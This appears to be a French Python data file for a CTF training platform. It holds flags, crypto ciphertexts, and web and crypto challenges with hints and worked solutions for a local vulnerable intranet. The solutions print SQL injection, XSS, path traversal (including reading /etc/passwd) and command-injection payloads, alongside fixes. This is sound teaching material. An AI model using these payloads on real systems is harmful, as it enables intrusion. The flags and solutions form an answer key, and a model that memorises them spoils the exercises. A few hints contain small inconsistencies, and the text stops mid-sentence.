"""Source unique des quêtes CHRONOS : utilisée par l'intranet vulnérable (vulnapp)
ET par le script d'initialisation de CTFd (seed_ctfd.py). Modifier un flag ici le
change partout — ne jamais dupliquer un flag à la main dans un autre fichier.

Convention de flag CHRONOS
---------------------------
Chaque secret est stocké ici SANS l'enveloppe, dans FLAGS (ex. "c3s4r_n3st_p4s...").
`wrapped(key)` reconstruit la forme affichée au joueur : flag{...}.
Règle de notation (voir README) : seule la partie ENTRE LES ACCOLADES fait foi.
CTFd accepte donc deux écritures pour chaque quête : `flag{inner}` et `inner` seul.

Couche Base64 (quêtes Web/Fichiers)
------------------------------------
Les 10 quêtes de l'intranet VulnCorp n'affichent plus le flag en clair : elles
affichent `b64(key)`, c'est-à-dire `flag{inner}` encodé en Base64. Le joueur doit
décoder lui-même ce Base64 (CyberChef, `base64 -d`, `atob()` dans la console du
navigateur...) pour lire le flag en clair. C'est volontaire : ça fait réviser le
Base64 avant même d'attaquer la catégorie Cryptographie.
"""

import base64

VULN_URL = "http://127.0.0.1:5000"
CTFD_URL = "http://127.0.0.1:8000"

FLAG_WRAP = "flag"

# ---------------------------------------------------------------------------
# Secrets bruts (SANS l'enveloppe flag{...}). Les quêtes crypto embarquent
# directement le texte chiffré/encodé dans leur énoncé (voir CHALLENGES ci-dessous),
# calculé une fois pour toutes à partir de ces mêmes valeurs.
# ---------------------------------------------------------------------------
FLAGS = {
    # --- Intranet VulnCorp (Base64 par-dessus) ---
    "source": "p4rch3m1n_d3_c0mm3nt41r3s",
    "robots": "l4_c4rt3_4u_tr3s0r_r0b0ts",
    "headers": "l3_murmur3_d3s_3n_t3t3s",
    "jslogin": "l3_p0rt13r_n41f_c0t3_cl13nt",
    "cookie": "l3_sc3au_f4ls1f14bl3",
    "idor": "l3_gr1m01r3_du_v01s1n",
    "sqli": "l4_p0rt3_s4ns_m0t_d3_p4ss3",
    "xss": "l3_m1r01r_3nch4nt3",
    "traversal": "l3s_4rch1v3s_1nt3rd1t3s",
    "cmdi": "l_3ch0_d3_l4_c0mm4nd3",
    # --- Grimoire des chiffres (Cryptographie) ---
    "cr_base64": "l_3nc0d4g3_n_3st_p4s_un_ch1ffr3m3nt",
    "cr_caesar": "c3s4r_n3st_p4s_un_ch1ffr3m3nt_f0rt",
    "cr_hash": "dragon",  # le mot cassé EST le flag (hash non salé, dans toute table arc-en-ciel)
    "cr_vigenere": "v1g3n3r3_c4ss3_p4r_l4_fr3qu3nc3",
    "cr_xor": "xor_empil3_c3d3_4u_crib_c0nnu",
    "cr_rsa": "731107",  # message RSA déchiffré (voir énoncé) : un nombre, pas du texte
    "cr_hashtrunc": "16_bits_n3_s0nt_j4m41s_un3_pr3uv3_v4l4bl3",
    "cr_hashext": "sh4256_s4ns_hm4c_s3t3nd_c0mm3_un_p4rch3m1n",
    "cr_rsa3": "cub3_r00t_4tt4qu3_qu4nd_l3_m3ss4g3_3st_tr0p_c0urt",
    "cr_rsa_common": "g3n3r4t3ur_f41bl3_m3m3_pr3m13r_p4rt4g3",
    # --- Premier pas dans Elyndor (tutoriel) ---
    "welcome": "premi3r_p4s_d4ns_elyndor",
    # --- Quêtes portées du Grimoire de Polygone (voir PORTAGE.md) ---
    "p_sqli": "uN10n_b4s3d_sql1_1s_f34rs0m3",
    "p_sqli_bb": "bo0l34n_or4cl3_on3_b1t_4t_4_t1m3",
    "p_sqli_bt": "t1m3_b4s3d_bl1nd_p4t13nc3_1s_4_v1rtu3",
    "p_sqli_nosql": "n0sql_0p3r4t0r_1nj3ct10n_byp4ss3d_4uth",
    "p_xss": "xss_c00k13_st34l1ng_w0rks",
    "p_cmdi": "c0mm4nd_1nj3ct10n_pwn3d",
    "p_lfi": "p4th_tr4v3rs4l_t0_th3_s3cr3t",
    "p_ssrf": "ssrf_p1v0t_1nt0_th3_1nt3rn4l_n3tw0rk",
    "p_idor": "1d0r_1ds_4r3_n0t_s3cr3ts",
    "p_bruteforce": "n0_r4t3_l1m1t_n0_mercy",
    "p_session": "t4mp3r_my_c00k13_4nd_b3c0m3_4dm1n",
    "p_idor_easy": "1d0r_f4c1l3_n0_4uth_4t_4ll",
    "p_idor_hard": "b0l4_g3t_r0ut3_f0rg0t_th3_0wn3rsh1p_ch3ck",
    "p_xss_easy": "xss_r3fl3ch13_z3ro_f1ltr3_f4c1l3",
    "p_xss_hard": "csp_un54f3_1nl1n3_bl4ckl1st_byp4ss3d",
    "p_lfi_easy": "0s_p4th_j01n_4bs0lut3_p4th_1gn0r3s_b4s3",
    "p_lfi_hard": "d0ubl3_dot_sl4sh_byp4ss3s_s1ngl3_p4ss_f1lt3r",
    "p_ssrf_easy": "ssrf_f4c1l3_l0c4lh0st_4dm1n_p4n3l",
    "p_ssrf_hard": "bl4ckl1st_f0rg0t_th3_l3g4cy_4l14s",
    # --- Scribes de Verre : PHP simulé (injection de code + webshell) ---
    "p_php_eval": "3v4l_php_3st_un3_p0rt3_0uv3rt3_sur_l3_sh3ll",
    "p_php_upload": "un_p0int_php_t3l3v3rs3_3st_un_w3bsh3ll",
    "p_php_filter": "l4_b4l1s3_h3r1t33_sc1pt_php_c0nt0urn3_l3_f1ltr3",
}


def wrapped(key: str) -> str:
    """Forme complète flag{...} — c'est ce qui est affiché au joueur."""
    return f"{FLAG_WRAP}{{{FLAGS[key]}}}"


def b64(key: str) -> str:
    """Base64 de la forme complète — c'est ce que l'intranet VulnCorp affiche réellement."""
    return base64.b64encode(wrapped(key).encode()).decode()


# ---------------------------------------------------------------------------
# Secrets chiffrés pré-calculés pour le Grimoire des chiffres (Cryptographie).
# Vérifiés par scripts/verify_crypto.py — ne pas les régénérer à la main.
# ---------------------------------------------------------------------------
CRYPTO = {
    "cr_base64_cipher": b64("cr_base64"),
    "cr_caesar_shift": 13,
    "cr_caesar_cipher": "synt{p3f4e_a3fg_c4f_ha_pu1sse3z3ag_s0eg}",
    "cr_hash_md5": "8621ffdbc5698829397d97767ac13db3",
    "cr_vigenere_key": "PYRAXIS",
    "cr_vigenere_cipher": "ujrg{s1o3f3g3_a4js3_m4z_d4_up3hu3kk3}",
    # XOR à clé répétée + encodages empilés (hex, puis base64 — à retirer dans
    # l'ordre inverse de leur ajout avant même de s'attaquer au XOR).
    "cr_xor_key": "PYRAXIS",
    "cr_xor_cipher_b64": (
        "MzYzNTMzMjYyMzMxM2MyMjA2MzcyYzI4MjAzZjYzMDYzMTcyM2M3YTBjNjQyYzBk"
        "MjIyYTIwMzEwZjNhNjIyZjM2M2MyZQ=="
    ),
    "cr_rsa_n": 1022117,
    "cr_rsa_p": 1009,
    "cr_rsa_q": 1013,
    "cr_rsa_e": 65537,
    "cr_rsa_c": 329894,
    # RSA racine cubique (e=3, pas de padding, m**3 < n : pas de wrap-around).
    "cr_rsa3_n": 15707179444011121730522348010100320363977981030092666954280180416084615402302945938436128123049145089110648191507878575447675939401239889490951849432228839864583779663177844420064127621249036705540353068596300162861554141444189806806881047384657006548124289670181612628728533475860347201706394473217495034200773087581449499278801187345397758437658963738555741564042372219391820773949243771617438678741080749642292990003863194789716840452177004315990649275241828015233196253042201,
    "cr_rsa3_e": 3,
    "cr_rsa3_c": 1465788982382863068851644455721440659105963978848844951764668989090782414874862853525499217705566579386729788448650004795697106892318220990442172086061224017784487806059015956094528384314767636661525284455261412960200109048649569187572748908933460578238658603905696366937659396729036827581632388440905570687665220352676846257880789971912055728188569227452801495982006791291236382362198527424858469,
    # RSA module commun : n1 et n2 partagent un même facteur premier p.
    "cr_rsa_common_n1": 58852000310677563625102261902922111758561804867726085419489331282448064249349376553800587029015928044592984188779489583140307633605652891456396275701608729240082463788411919596376914071417708505849952984772964396180162770594830286482282867797670775441990066501353585281430804333580274399701620928389675097049,
    "cr_rsa_common_n2": 63092581312306438876166082433383961750675564284647212203018941698877498086707869536723312128773751313782066394984033156605821070170276390240748941191812707983045542830137986741745204055065081922261988065987084371847380691799366930137683594731750440288615238878804135085428352949036029603035893521794058988171,
    "cr_rsa_common_e": 65537,
    "cr_rsa_common_c1": 13216361831670930134274363058951596436433915811299640121551108959538020029108178410936248214536356660165542235531304090926627166150778257048991060885403935774308747531159747291708458438856271593974618082540061700317403106922096830282011580564428049468718744400519025640796957043809947014811423075899545674084,
}


# ---------------------------------------------------------------------------
# Quêtes de l'intranet VulnCorp (Web). "path" = page de vulnapp à attaquer.
# ---------------------------------------------------------------------------
WEB_CHALLENGES = [
    {
        "key": "source",
        "name": "Le Message de l'Éclaireuse Elfe — Commentaire HTML",
        "category": "1 — La Forêt des Elfes (Repérage)",
        "value": 50,
        "difficulty": "Facile",
        "path": "/lab/source",
        "description": (
            "Une éclaireuse elfe a noté ses observations à la hâte sur l'écorce d'un message, sans "
            "effacer son brouillon. Ce qui s'affiche à l'écran n'est pas tout ce que le message (le HTML) contient réellement."
        ),
        "hint": "Clic droit sur la page puis **Afficher le code source** (`Ctrl+U`). Cherche les commentaires `<!-- ... -->`.",
        "solution": """## La faille : secret laissé dans un commentaire HTML

Le navigateur reçoit **tout** le HTML envoyé par le serveur, y compris les commentaires `<!-- ... -->`.
Ils ne s'affichent pas à l'écran, mais n'importe qui peut les lire en regardant le code source.

### Comment tu l'as exploitée
1. Ouvrir `/lab/source`.
2. `Ctrl+U` (afficher le code source de la page).
3. Lire le commentaire laissé par l'éclaireuse : il contient un flag... encodé en Base64. Décode-le.

### Pourquoi c'est dangereux en vrai
Des développeurs y laissent des notes, des identifiants de test, des URLs internes, des clés d'API.
C'est la toute première chose qu'un attaquant regarde sur un site.

### Comment on referme ce sceau
- Ne jamais mettre de secret dans du code envoyé au client (HTML, JS, CSS).
- Supprimer les commentaires de debug avant la mise en production (minification, revue de code).
""",
    },
    {
        "key": "robots",
        "name": "La Carte du Garde-Forêt — robots.txt",
        "category": "1 — La Forêt des Elfes (Repérage)",
        "value": 50,
        "difficulty": "Facile",
        "path": "/",
        "description": (
            "Le garde-forêt elfe demande poliment aux voyageurs (les moteurs de recherche) de ne pas "
            "s'aventurer dans certaines clairières. Toi, tu n'es pas un voyageur ordinaire — rien ne t'empêche de lire sa liste."
        ),
        "hint": "Il existe un fichier standard à la racine des sites web pour parler aux robots d'indexation : `/robots.txt`.",
        "solution": """## La faille : chemins sensibles révélés par robots.txt

`robots.txt` indique aux moteurs de recherche ce qu'ils ne doivent **pas** indexer.
Ce n'est **pas** une protection : c'est un fichier public que tout le monde peut lire.

### Comment tu l'as exploitée
1. Ouvrir `/robots.txt`.
2. Repérer la ligne `Disallow: /zone-secrete-x7/`.
3. Visiter `/zone-secrete-x7/` : la page affiche le flag (en Base64 — décode-le).

### Pourquoi c'est dangereux en vrai
Lister ses pages « cachées » dans `robots.txt` revient à donner une carte au trésor à l'attaquant
(pages d'admin, sauvegardes, environnements de test...).

### Comment on referme ce sceau
- Protéger les pages sensibles par une **authentification**, jamais par l'obscurité.
- Ne pas mentionner de chemins sensibles dans `robots.txt`.
""",
    },
    {
        "key": "headers",
        "name": "Le Murmure des Feuilles — En-tête HTTP",
        "category": "1 — La Forêt des Elfes (Repérage)",
        "value": 50,
        "difficulty": "Facile",
        "path": "/lab/headers",
        "description": (
            "Cette page semble vide. Pourtant le serveur t'a chuchoté plus d'informations "
            "que ce que tu vois à l'écran."
        ),
        "hint": "`F12` > onglet **Réseau**, recharge la page et regarde les **en-têtes de réponse**. Ou : `curl -i <url>`.",
        "solution": """## La faille : fuite d'information dans les en-têtes HTTP

Chaque réponse HTTP contient des **en-têtes** (headers) invisibles dans la page rendue :
`Server`, `Set-Cookie`, `X-Powered-By`... Ici le serveur ajoute un en-tête personnalisé `X-Flag`.

### Comment tu l'as exploitée
- Navigateur : `F12` > **Réseau** > recharger > cliquer sur la requête `/lab/headers` > **En-têtes de réponse** > `X-Flag`.
- Ou en ligne de commande : `curl -i http://127.0.0.1:5000/lab/headers`
- Le contenu de `X-Flag` est en Base64 : décode-le pour lire le flag.

### Pourquoi c'est dangereux en vrai
Les en-têtes trahissent souvent la version exacte du serveur ou du framework (`Server: Apache/2.4.49`),
ce qui permet de chercher des failles connues pour cette version précise.

### Comment on referme ce sceau
- Ne pas renvoyer d'informations internes dans les en-têtes.
- Masquer les bannières de version (`ServerTokens Prod`, suppression de `X-Powered-By`).
""",
    },
    {
        "key": "jslogin",
        "name": "Le Forgeron Naïf — Vérification Côté Client",
        "category": "2 — Les Forges Naines (Authentification)",
        "value": 100,
        "difficulty": "Normal",
        "path": "/lab/js-login",
        "description": (
            "L'accès à cette forge naine est protégé par un mot de passe. Le forgeron affirme : "
            "« la vérification se fait dans le navigateur, c'est plus rapide. »"
        ),
        "hint": "La vérification du mot de passe se fait en JavaScript, donc le code est chez toi. Lis le script dans le code source (`Ctrl+U`).",
        "solution": """## La faille : vérification côté client

Le mot de passe est comparé **dans le JavaScript** de la page. Or tout le code JavaScript est
envoyé au navigateur : l'utilisateur peut le lire et le modifier.

### Comment tu l'as exploitée
1. Ouvrir `/lab/js-login` puis `Ctrl+U`.
2. Dans le script on trouve : `if (pwd === "letmein2024")`.
3. Saisir `letmein2024` dans le formulaire : le flag (Base64) s'affiche.

### Pourquoi c'est dangereux en vrai
Toute vérification faite uniquement côté client peut être lue, contournée ou désactivée
(console du navigateur, proxy comme Burp Suite...).

### Comment on referme ce sceau
- La vérification d'un mot de passe doit **toujours** se faire **côté serveur**.
- Le JavaScript peut valider un formulaire pour le confort de l'utilisateur, jamais pour la sécurité.
""",
    },
    {
        "key": "cookie",
        "name": "L'Apprenti Devenu Maître-Forgeron — Cookie de Rôle Non Signé",
        "category": "2 — Les Forges Naines (Authentification)",
        "value": 100,
        "difficulty": "Normal",
        "path": "/lab/cookie",
        "description": (
            "Tu es connecté en tant qu'apprenti sur ce panneau de forge. Seuls les maîtres-forgerons "
            "voient le secret. Comment la forge sait-elle qui tu es ?"
        ),
        "hint": "`F12` > onglet **Application** (Chrome) ou **Stockage** (Firefox) > **Cookies**. Regarde la valeur du cookie `role` et modifie-la.",
        "solution": """## La faille : rôle stocké dans un cookie non signé

Le serveur dépose un cookie `role=guest` et lui fait **confiance** pour décider des droits.
Les cookies sont stockés dans le navigateur : l'utilisateur peut les modifier librement.

### Comment tu l'as exploitée
1. Ouvrir `/lab/cookie`.
2. `F12` > **Application** / **Stockage** > **Cookies** > `http://127.0.0.1:5000`.
3. Changer la valeur de `role` de `guest` en `admin`.
4. Recharger la page : le flag (Base64) s'affiche.

En ligne de commande : `curl -b "role=admin" http://127.0.0.1:5000/lab/cookie`

### Pourquoi c'est dangereux en vrai
Élévation de privilèges immédiate : n'importe quel visiteur devient administrateur.

### Comment on referme ce sceau
- Stocker le rôle **côté serveur** (session) et ne donner au client qu'un identifiant de session aléatoire.
- Si une donnée doit être dans un cookie, la **signer** (HMAC, JWT correctement vérifié) pour détecter toute modification.
""",
    },
    {
        "key": "idor",
        "name": "Le Registre du Voyageur Voisin — IDOR",
        "category": "3 — Les Ponts du Troll (Contrôle d'accès)",
        "value": 100,
        "difficulty": "Normal",
        "path": "/lab/idor/profile?id=3",
        "description": (
            "Le troll du pont tient un registre des voyageurs. Tu es inscrit comme `stagiaire` et tu "
            "peux consulter ta propre fiche (profil). Le péager en chef a sûrement une fiche lui aussi..."
        ),
        "hint": "Regarde l'URL : `?id=3`. Que se passe-t-il si tu changes ce nombre ?",
        "solution": """## La faille : IDOR (Insecure Direct Object Reference)

Le serveur affiche le profil dont l'identifiant est passé dans l'URL (`?id=3`) **sans vérifier**
que ce profil appartient à l'utilisateur connecté.

### Comment tu l'as exploitée
1. Ouvrir `/lab/idor/profile?id=3` (ton profil).
2. Remplacer `3` par `1` : `/lab/idor/profile?id=1`.
3. C'est le profil de l'admin : ses notes privées contiennent le flag (Base64).

### Pourquoi c'est dangereux en vrai
Une des failles les plus fréquentes en vrai (OWASP Top 10 n°1 : *Broken Access Control*).
On peut lire ou modifier les factures, messages, données personnelles d'autres utilisateurs
simplement en changeant un numéro dans l'URL.

### Comment on referme ce sceau
- À **chaque** requête, vérifier côté serveur que l'utilisateur a le droit d'accéder à l'objet demandé.
- Des identifiants aléatoires (UUID) compliquent la devinette mais **ne remplacent pas** ce contrôle.
""",
    },
    {
        "key": "sqli",
        "name": "Le Portail du Camp Orc — Injection SQL",
        "category": "4 — Le Camp des Orcs (Injection)",
        "value": 150,
        "difficulty": "Normal",
        "path": "/lab/sqli",
        "description": (
            "Connecte-toi en tant que chef de guerre (`admin`). Tu ne connais pas son mot de passe, "
            "mais le formulaire de connexion du camp orc construit sa requête SQL de façon un peu naïve (la requête exécutée est affichée pour t'aider)."
        ),
        "hint": "Ce que tu tapes est collé tel quel entre des apostrophes `'...'` dans la requête SQL. Une apostrophe dans ta saisie referme cette chaîne plus tôt que prévu. Le langage SQL a aussi une syntaxe de commentaire qui annule le reste de la ligne : si tu l'ajoutes juste après avoir refermé la chaîne, que devient la vérification du mot de passe ?",
        "solution": """## La faille : injection SQL

Le serveur fabrique la requête en **concaténant** les saisies de l'utilisateur :

```sql
SELECT * FROM users WHERE username = '<saisie>' AND password = '<saisie>'
```

Une apostrophe `'` dans la saisie ferme la chaîne et permet d'écrire du SQL.

### Comment tu l'as exploitée
Nom d'utilisateur : `admin'--` (mot de passe : n'importe quoi). La requête devient :

```sql
SELECT * FROM users WHERE username = 'admin'--' AND password = 'x'
```

`--` met en commentaire la vérification du mot de passe : on est connecté en `admin`,
et le flag (Base64) s'affiche. Variante classique : mot de passe `' OR '1'='1`.

### Pourquoi c'est dangereux en vrai
Contournement d'authentification, vol de toute la base de données, parfois prise de contrôle du serveur.

### Comment on referme ce sceau
Utiliser des **requêtes préparées** (paramétrées), jamais de concaténation :

```python
cur.execute("SELECT * FROM users WHERE username = ? AND password = ?", (user, pwd))
```

Et stocker les mots de passe hachés (bcrypt, argon2), jamais en clair.
""",
    },
    {
        "key": "xss",
        "name": "Le Miroir Enchanté — XSS Réfléchie",
        "category": "4 — Le Camp des Orcs (Injection)",
        "value": 150,
        "difficulty": "Normal",
        "path": "/lab/xss",
        "description": (
            "Ce moteur de recherche du camp orc répète ce que tu cherches, un peu trop fidèlement. "
            "Arrive à faire exécuter du **JavaScript** par la page (par exemple une `alert`)."
        ),
        "hint": "Ta recherche est réinsérée dans le HTML sans être échappée. Quelle balise HTML, une fois posée dans la page, fait exécuter du JavaScript par le navigateur qui la lit ?",
        "solution": """## La faille : XSS réfléchie (Cross-Site Scripting)

Le paramètre `q` est réinséré **tel quel** dans le HTML de la page. Si on y met une balise,
le navigateur l'interprète comme du code.

### Comment tu l'as exploitée
Rechercher `<script>alert(1)</script>`, ou ouvrir directement :

`/lab/xss?q=<script>alert(1)</script>`

L'alerte s'affiche, le serveur détecte la charge et affiche le flag (Base64).
Autre charge qui fonctionne : `<img src=x onerror=alert(1)>`.

### Pourquoi c'est dangereux en vrai
L'attaquant envoie ce lien piégé à une victime : le script s'exécute **dans son navigateur,
sur le site de confiance**. Il peut voler ses cookies de session, agir en son nom, afficher
un faux formulaire de connexion...

### Comment on referme ce sceau
- **Échapper** toute donnée utilisateur à l'affichage (`<` devient `&lt;`). Les moteurs de
  templates (Jinja2, Twig, React...) le font par défaut : ne pas désactiver cette protection
  (`|safe`, `innerHTML`...).
- Ajouter une **Content-Security-Policy** et des cookies `HttpOnly`.
""",
    },
    {
        "key": "traversal",
        "name": "Les Archives Interdites — Path Traversal",
        "category": "5 — L'Archive des Humains (Fichiers)",
        "value": 150,
        "difficulty": "Normal",
        "path": "/lab/traversal/view?file=bienvenue.txt",
        "description": (
            "Une visionneuse de documents publics. Les documents sont rangés dans `files/public/`. "
            "Le flag, lui, est dans `files/secret/flag.txt` — et il est chiffré en Base64."
        ),
        "hint": "Dans un chemin de fichier, `..` veut dire « le dossier parent ». `files/public/` et `files/secret/` partagent le même parent `files/` — combine `..` avec le nom du dossier et du fichier que tu cherches.",
        "solution": """## La faille : Path Traversal (traversée de répertoires)

Le serveur ouvre `files/public/` + `<paramètre file>` sans vérifier le résultat. Avec `..`,
on remonte d'un dossier et on sort du répertoire autorisé.

### Comment tu l'as exploitée
`/lab/traversal/view?file=../secret/flag.txt`

Le chemin devient `files/public/../secret/flag.txt` = `files/secret/flag.txt` : le document
secret s'affiche (son contenu est en Base64 — décode-le).

### Pourquoi c'est dangereux en vrai
Sur un vrai serveur on lit `/etc/passwd`, les fichiers de configuration, les clés, le code
source... (`../../../../etc/passwd`).

### Comment on referme ce sceau
- Ne pas utiliser directement un nom de fichier fourni par l'utilisateur : utiliser une
  **liste blanche** ou un identifiant.
- Sinon, normaliser le chemin (`os.path.realpath`) et **vérifier qu'il reste dans le dossier
  autorisé** avant de l'ouvrir.
""",
    },
    {
        "key": "cmdi",
        "name": "Le Cri de Guerre Orc — Injection de Commande",
        "category": "4 — Le Camp des Orcs (Injection)",
        "value": 200,
        "difficulty": "Difficile",
        "path": "/lab/cmd",
        "description": (
            "Un outil d'administration réseau du camp orc qui fait un `ping` vers l'adresse de ton choix. "
            "En coulisses, le serveur exécute `ping -c 1 <ton entrée>` dans un shell. "
            "Un fichier `flag.txt` se trouve dans le dossier courant.\n\n"
            "*(Le shell est simulé : rien n'est réellement exécuté sur ta machine.)*"
        ),
        "hint": "Dans un shell, `;` enchaîne une seconde commande après la première, quoi qu'il arrive à celle-ci. Une fois que tu sais lister le dossier courant, la même idée permet de lire n'importe quel fichier qui s'y trouve.",
        "solution": """## La faille : injection de commande (OS command injection)

Le serveur construit une commande shell en collant ta saisie : `ping -c 1 ` + saisie.
Les caractères spéciaux du shell (`;`, `&&`, `|`) permettent d'**ajouter d'autres commandes**.

### Comment tu l'as exploitée
1. `127.0.0.1; ls` : liste le dossier, on voit `flag.txt`.
2. `127.0.0.1; cat flag.txt` : affiche le flag (Base64 — décode-le).

Fonctionne aussi avec `127.0.0.1 && cat flag.txt` ou `127.0.0.1 | cat flag.txt`.

### Pourquoi c'est dangereux en vrai
C'est l'une des failles les plus critiques : l'attaquant exécute **n'importe quelle commande**
sur le serveur (vol de données, installation d'une porte dérobée, rebond vers le réseau interne).

### Comment on referme ce sceau
- Ne jamais passer une saisie utilisateur à un shell. Utiliser une bibliothèque ou un appel
  sans shell avec une liste d'arguments : `subprocess.run(["ping", "-c", "1", ip])`.
- Valider strictement l'entrée (ici : une adresse IP valide uniquement, via `ipaddress.ip_address(ip)`).
""",
    },
]


# ---------------------------------------------------------------------------
# Grimoire des chiffres (Cryptographie) — hors ligne, pas de serveur à attaquer.
# Chaque quête cite un outil différent, adapté au chiffre du jour.
# ---------------------------------------------------------------------------
CRYPTO_CHALLENGES = [
    {
        "key": "cr_base64",
        "name": "Le Sceau du Coffre — Base64",
        "category": "6 — Le Trésor du Dragon (Cryptographie)",
        "value": 50,
        "difficulty": "Facile",
        "description": f"""Un apprenti alchimiste a scellé un coffre avec ce qu'il croit être un "chiffrement
puissant". Ce n'est pas un chiffrement : c'est un **encodage**, le Base64 — réversible sans
aucune clé, par n'importe qui.

```
{CRYPTO['cr_base64_cipher']}
```

**Outil conseillé :** [CyberChef](https://gchq.github.io/CyberChef/) — recette **From Base64**
(glisse-dépose), ou en une ligne : `echo "<texte>" | base64 -d`, ou dans la console du
navigateur : `atob("...")`.
""",
        "hint": "Base64 n'utilise que les lettres A-Z/a-z, les chiffres 0-9, `+`, `/` et `=` en fin de chaîne. Reconnaître l'alphabet, c'est déjà la moitié du travail.",
        "solution": """## La leçon : encodage ≠ chiffrement

Le Base64 transforme des octets en texte lisible (pour les transmettre sans les abîmer dans un
mail, une URL, du JSON...). Il n'y a **aucune clé secrète** : toute personne qui reconnaît du
Base64 peut le décoder instantanément.

### Comment tu l'as cassé
Coller le texte dans CyberChef (recette *From Base64*) ou lancer `base64 -d` : le flag apparaît
directement en clair, sans aucun calcul.

### Pourquoi c'est important de le savoir
C'est exactement cette technique qu'il te faudra pour **toutes** les quêtes des royaumes
d'Elyndor (Web) et de l'Archive des Humains (Fichiers) : elles cachent désormais leur flag derrière
une couche de Base64, pas pour le "chiffrer", juste pour t'obliger à vérifier que tu sais faire
la différence entre "illisible" et "secret".

### Comment Chronos renforcerait ce coffre
- Ne jamais présenter du Base64 comme une protection : il ne protège de rien.
- Pour un vrai secret, utiliser un chiffrement authentifié (AES-GCM, ChaCha20-Poly1305) avec
  une clé qui, elle, reste secrète.
""",
    },
    {
        "key": "cr_caesar",
        "name": "Le Message du Héraut Imprudent — Chiffre de César",
        "category": "6 — Le Trésor du Dragon (Cryptographie)",
        "value": 75,
        "difficulty": "Facile",
        "description": f"""Le héraut qui porte les messages du Dragon s'est cru malin. Il a juste décalé
chaque lettre de l'alphabet d'un même nombre de rangs.

```
{CRYPTO['cr_caesar_cipher']}
```

**Outil conseillé :** [dCode — Chiffre de César](https://www.dcode.fr/chiffre-cesar) (bouton
"Force brute", il n'y a que 25 décalages possibles), ou CyberChef, recette **ROT13 Brute Force**.
""",
        "hint": "Un décalage de César ne touche jamais les chiffres, les `_`, les `{` ni les `}` — seulement les lettres. Le mot `CHRONOS` au début doit te dire quel décalage est le bon.",
        "solution": f"""## La leçon : le chiffre de César (chiffrement par substitution monoalphabétique)

Chaque lettre est remplacée par celle située N rangs plus loin dans l'alphabet (ici N = {CRYPTO['cr_caesar_shift']},
donc A→N, B→O... c'est le cas particulier appelé **ROT13**). Les chiffres et symboles ne
sont pas touchés.

### Comment tu l'as cassé
Il n'existe que 25 décalages possibles (26 lettres - le décalage nul) : une **force brute**
manuelle ou automatisée (dCode, CyberChef) les essaie tous en une fraction de seconde et
reconnaît `flag{{...}}` dans les résultats.

### Pourquoi c'est dangereux en vrai
Aucun système sérieux n'utilise plus César depuis l'Antiquité (c'est littéralement la méthode
de Jules César). Avec seulement 25 clés possibles, il se casse plus vite qu'on ne le lit.

### Comment Chronos renforcerait ce message
- Un chiffrement moderne (AES) a un espace de clés de l'ordre de 2^128 — pas 25.
- La taille de l'espace des clés, seule, ne suffit pas non plus (voir la quête Vigenère) :
  il faut aussi qu'aucune structure statistique du texte clair ne survive au chiffrement.
""",
    },
    {
        "key": "cr_hash",
        "name": "Le Registre du Gardien du Trésor — Hash à Casser",
        "category": "6 — Le Trésor du Dragon (Cryptographie)",
        "value": 100,
        "difficulty": "Normal",
        "description": f"""Le gardien du trésor du Dragon ne stocke jamais les mots de passe en clair — bonne
pratique. Mais il utilise MD5, sans sel, sur un mot commun. Voici l'empreinte trouvée dans son registre :

```
{CRYPTO['cr_hash_md5']}
```

Le mot d'origine une fois retrouvé EST le flag : `flag{{mot_trouvé}}`.

**Outil conseillé :** [CrackStation](https://crackstation.net/) — colle l'empreinte, c'est une
recherche inversée dans une table arc-en-ciel géante de mots déjà hachés.
""",
        "hint": "C'est un mot anglais très courant, le genre de mot-clé fantasy qu'on trouve dans toutes les listes de mots de passe populaires.",
        "solution": f"""## La leçon : hash rapide + pas de sel = mot de passe en clair

MD5 est un hash **rapide**, conçu pour l'intégrité de fichiers, pas pour les mots de passe.
Sans **sel** (une valeur aléatoire unique par mot de passe), deux comptes avec le même mot de
passe ont le même hash — et quiconque a déjà haché tout un dictionnaire (table arc-en-ciel)
peut retrouver le mot d'origine en une recherche.

### Comment tu l'as cassé
CrackStation a déjà pré-calculé le MD5 de milliards de mots courants. Coller l'empreinte suffit :
le mot `{FLAGS['cr_hash']}` ressort immédiatement — c'est directement `flag{{{FLAGS['cr_hash']}}}`.

### Pourquoi c'est dangereux en vrai
Des fuites de bases entières (hash non salés) permettent de retrouver instantanément des millions
de mots de passe, car beaucoup d'utilisateurs réutilisent des mots courants.

### Comment Chronos renforcerait ce registre
- Utiliser un hash **lent et salé**, conçu pour les mots de passe : bcrypt, argon2, scrypt.
- Même avec un mot de passe faible, un hash lent rend l'attaque par dictionnaire beaucoup plus coûteuse.
""",
    },
    {
        "key": "cr_vigenere",
        "name": "Le Carnet du Marchand — Chiffre de Vigenère",
        "category": "6 — Le Trésor du Dragon (Cryptographie)",
        "value": 150,
        "difficulty": "Normal",
        "description": f"""Le marchand qui ravitaille l'antre du Dragon chiffre son registre de comptes avec
le nom du Dragon lui-même, répété pour couvrir tout le message (chiffre de Vigenère) :

```
{CRYPTO['cr_vigenere_cipher']}
```

*(Théorie du chiffre de Vigenère : voir la page* **Les Cours** *, section 6.)*

**Le format du flag est ton meilleur allié.** Tout flag commence par `flag{{` — c'est
un **crib** (texte clair connu) : comparer ces 9 lettres au début du chiffré donne directement
le début de la clé répétée, sans avoir besoin de connaître le mot cherché à l'avance.

**Outil conseillé :** [dCode — Chiffre de Vigenère](https://www.dcode.fr/chiffre-vigenere)
(mode "Déchiffrer" une fois la clé trouvée, ou "Forcer le déchiffrement" pour la chercher
automatiquement).
""",
        "hint": "Compare lettre à lettre `flag{` (le début connu de tout flag) au début du texte chiffré : la différence entre les deux, position par position, te donne directement les premières lettres de la clé. Vérifie ensuite qu'elle se répète proprement — c'est un nom propre, court, celui du gardien de ce trésor.",
        "solution": f"""## La leçon : le chiffre de Vigenère (substitution polyalphabétique)

Vigenère décale chaque lettre d'un montant **différent**, donné par la lettre correspondante
d'une clé répétée (ici `{CRYPTO['cr_vigenere_key']}`). Pendant longtemps on l'a cru incassable
("le chiffre indéchiffrable") car il lisse les fréquences de lettres d'une langue — contrairement
à César.

### Comment tu l'as cassé
Le format `flag{{...}}` est un **crib** connu d'avance : comparer `flag{{` au début du
chiffré, lettre à lettre, révèle directement les 9 premières lettres de la clé — ici
`{CRYPTO['cr_vigenere_key']}`, qui se répète ensuite proprement sur tout le reste du message
(un joli clin d'œil : c'est le nom du Dragon qui garde ce trésor — le marchand n'aurait jamais
dû s'en servir comme clé). Une fois la clé confirmée, le
déchiffrement est direct sur dCode ou CyberChef. *(Sans aucun crib, on le casse quand même :
